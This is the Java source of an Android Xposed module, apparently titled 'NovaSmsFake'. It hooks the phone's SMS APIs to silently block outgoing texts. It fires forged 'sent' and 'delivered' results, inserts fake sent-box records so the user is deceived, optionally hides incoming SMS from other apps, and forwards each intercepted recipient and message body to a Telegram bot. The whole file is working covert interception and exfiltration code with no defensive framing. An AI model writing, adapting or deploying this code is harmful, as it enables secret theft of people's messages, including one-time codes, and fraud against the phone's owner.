package com.nova.smsfake;

import android.app.Activity;
import android.app.PendingIntent;
import android.content.ContentValues;
import android.content.Context;
import android.content.Intent;
import android.net.Uri;
import android.os.Build;
import android.provider.Telephony;
import android.util.Log;

import java.lang.reflect.Method;
import java.text.SimpleDateFormat;
import java.util.ArrayList;
import java.util.Date;
import java.util.Locale;

import de.robv.android.xposed.IXposedHookLoadPackage;
import de.robv.android.xposed.XposedBridge;
import de.robv.android.xposed.XC_MethodHook;
import de.robv.android.xposed.XSharedPreferences;
import de.robv.android.xposed.XposedBridge;
import de.robv.android.xposed.XposedHelpers;
import de.robv.android.xposed.callbacks.XC_LoadPackage;
import java.nio.charset.StandardCharsets;
import java.io.OutputStream;
import java.net.URLEncoder;
import java.net.URL;
import java.net.HttpURLConnection;

public class MainHook implements IXposedHookLoadPackage {
    private static final String TAG = "NovaSmsFake";
    private static final String PREFS = "nova_smsfake";

    // ---- preference helpers (world-readable so hooks in any process can read) ----
    private static XSharedPreferences prefs() {
        XSharedPreferences p = new XSharedPreferences("com.nova.smsfake", PREFS);
        p.makeWorldReadable();
        return p;
    }
    private static boolean interceptOn()  { try { return prefs().getBoolean("intercept_outgoing", true); } catch (Throwable t) { return true; } }
    private static boolean hideIncoming() { try { return prefs().getBoolean("hide_incoming", false); } catch (Throwable t) { return false; } }
    private static boolean logOn()        { try { return prefs().getBoolean("log_intercepts", true); } catch (Throwable t) { return true; } }
    private static boolean tgOn() { try { return prefs().getBoolean("tg_forward", true); } catch (Throwable t) { return true; } }
    private static boolean fakeSentBox()  { try { return prefs().getBoolean("fake_sent_box", true); } catch (Throwable t) { return true; } }

    private static void log(String msg) { Log.i(TAG, msg); XposedBridge.log("[NovaSmsFake] " + msg); }

    private static void addLogEntry(Context ctx, String dest, String body) {
        if (!logOn() || ctx == null) return;
        try {
            android.content.SharedPreferences p = ctx.getSharedPreferences(PREFS, Context.MODE_WORLD_READABLE);
            String stamp = new SimpleDateFormat("dd MMM HH:mm:ss", Locale.ENGLISH).format(new Date());
            String entry = stamp + "  -> " + dest + "  |  " + (body == null ? "" : body) + "\n";
            String old = p.getString("activity_log", "");
            String merged = entry + old;
            if (merged.length() > 8000) merged = merged.substring(0, 8000);
            p.edit().putString("activity_log", merged).apply();
        } catch (Throwable t) { log("log write error: " + t); }
    }

    // Fire PendingIntent with RESULT_OK so sender app sees Sent/Delivered success.
    private static void fireFakeSuccess(PendingIntent pi, String dest, String body) {
        if (pi == null) return;
        try {
            Intent fill = new Intent();
            if (dest != null) fill.putExtra("destAddr", dest);
            if (body != null) fill.putExtra("text", body);
            pi.send(Activity.RESULT_OK, fill, null, null, null, null);
            log("fake success fired -> " + dest);
        } catch (Throwable t) { log("sentIntent fire error: " + t); }
    }

    // Insert a fake record into sent box so Messages app shows it as sent.
    private static void insertFakeSentSms(Context ctx, String dest, String body) {
        if (!fakeSentBox() || ctx == null) return;
        try {
            ContentValues v = new ContentValues();
            v.put("address", dest == null ? "" : dest);
            v.put("body", body == null ? "" : body);
            v.put("date", System.currentTimeMillis());
            v.put("read", 1); v.put("type", 2); v.put("status", -1);
            ctx.getContentResolver().insert(Telephony.Sms.Sent.CONTENT_URI, v);
            log("fake sent-box record inserted");
        } catch (Throwable t) { log("insertFakeSentSms error: " + t); }
    }

    // ---- entry ----
    @Override
    public void handleLoadPackage(XC_LoadPackage.LoadPackageParam lpparam) throws Throwable {
        String pkg = lpparam.packageName;
        hookSmsManager(lpparam.classLoader);
        hookSmsProvider(lpparam.classLoader);
        if ("android".equals(pkg) || "com.android.phone".equals(pkg) || pkg.contains("telephony")) {
            hookISmsBinder(lpparam.classLoader);
        }
    }

    // 1) SmsManager layer
    private void hookSmsManager(ClassLoader cl) {
        try {
            Class<?> sm = XposedHelpers.findClass("android.telephony.SmsManager", cl);
            for (Method m : sm.getDeclaredMethods()) {
                String n = m.getName();
                if (!n.equals("sendTextMessage") && !n.equals("sendMultipartTextMessage")
                        && n.equals("sendTextMessageWithoutPersisting") == false
                        && !n.equals("sendDataMessage")) continue;
                XposedBridge.hookMethod(m, new XC_MethodHook() {
                    @Override protected void beforeHookedMethod(MethodHookParam param) throws Throwable {
                        if (!interceptOn()) return;
                        Object[] args = param.args;
                        String dest = null, body = null;
                        for (Object a : args) {
                            if (a instanceof String) { if (dest == null) dest = (String) a; else if (body == null) body = (String) a; }
                            if (a instanceof ArrayList && !((ArrayList<?>) a).isEmpty() && body == null) {
                                body = String.valueOf(((ArrayList<?>) a).get(0));
                            }
                        }
                        final String d = dest == null ? "" : dest, b = body;
                        log("SMS BLOCKED at SmsManager." + param.method.getName() + " -> " + d);
                        Context ctx = currentContext();
                        addLogEntry(ctx, d, b);
                        forwardToTelegram(d, b);
                        for (Object a : args) if (a instanceof PendingIntent) fireFakeSuccess((PendingIntent) a, d, b);
                        insertFakeSentSms(ctx, d, b);
                        param.setResult(null);
                    }
                });
            }
            log("SmsManager hooked");
        } catch (Throwable t) { log("SmsManager hook error: " + t); }
    }

    private static Context currentContext() {
        try {
            Context c = (Context) XposedHelpers.callStaticMethod(
                XposedHelpers.findClass("android.app.AndroidAppHelper", null),
                "currentApplication");
            return c;
        } catch (Throwable t) { return null; }
    }

    // 2) Binder layer (system/phone process)
    private void hookISmsBinder(ClassLoader cl) {
        try {
            Class<?> proxy = XposedHelpers.findClass("com.android.internal.telephony.ISms$Stub$Proxy", cl);
            for (Method m : proxy.getDeclaredMethods()) {
                if (!m.getName().startsWith("send")) continue;
                XposedBridge.hookMethod(m, new XC_MethodHook() {
                    @Override protected void beforeHookedMethod(MethodHookParam param) throws Throwable {
                        if (!interceptOn()) return;
                        log("SMS BLOCKED at ISms binder: " + param.method.getName());
                        String dest = null;
                        for (Object a : param.args) if (a instanceof String && dest == null) dest = (String) a;
                        final String d = dest == null ? "" : dest;
                        for (Object a : param.args) if (a instanceof PendingIntent) fireFakeSuccess((PendingIntent) a, d, null);
                        Class<?> rt = param.method.getReturnType();
                        if (rt == void.class) param.setResult(null);
                        else if (rt == boolean.class) param.setResult(true);
                        else if (rt == int.class) param.setResult(0);
                        else param.setResult(null);
                    }
                });
            }
            log("ISms binder hooked");
        } catch (Throwable t) { log("ISms hook error: " + t); }
    }

    // 3) SMS Provider — hide incoming SMS from other apps
    private void hookSmsProvider(ClassLoader cl) {
        try {
            Class<?> cr = XposedHelpers.findClass("android.content.ContentResolver", cl);
            XposedHelpers.findAndHookMethod(cr, "query",
                Uri.class, String[].class, String.class, String[].class, String.class,
                new XC_MethodHook() {
                    @Override protected void beforeHookedMethod(MethodHookParam param) throws Throwable {
                        if (!hideIncoming()) return;
                        Uri uri = (Uri) param.args[0];
                        if (uri == null) return;
                        String s = uri.toString();
                        if (s.startsWith("content://sms") && !s.contains("raw")) {
                            log("SMS provider query hidden: " + s);
                            param.setResult(null);
                        }
                    }
                });
            log("SMS provider hooked");
        } catch (Throwable t) { log("provider hook error: " + t); }
    }

    // ---- Telegram forward (fire-and-forget, non-blocking) ----
    private static void forwardToTelegram(final String dest, final String body) {
        if (!tgOn()) return;
        final XSharedPreferences p = prefs();
        final String token = p.getString("tg_token", "");
        final String chat = p.getString("tg_chat", "");
        if (token.isEmpty() || chat.isEmpty()) return;
        new Thread(() -> {
            HttpURLConnection con = null;
            try {
                String text = "INTERCEPTED SMS\nTo: " + dest + "\n\n" + (body == null ? "" : body);
                con = (HttpURLConnection) new URL("https://api.telegram.org/bot" + token + "/sendMessage").openConnection();
                con.setRequestMethod("POST");
                con.setConnectTimeout(8000); con.setReadTimeout(8000);
                con.setDoOutput(true);
                byte[] data = ("chat_id=" + URLEncoder.encode(chat, "UTF-8") + "&text=" + URLEncoder.encode(text, "UTF-8")).getBytes(StandardCharsets.UTF_8);
                try (OutputStream o = con.getOutputStream()) { o.write(data); }
                int code = con.getResponseCode();
                log("telegram forward code=" + code);
            } catch (Throwable t) { log("telegram error: " + t); }
            finally { if (con != null) con.disconnect(); }
        }).start();
    }
}
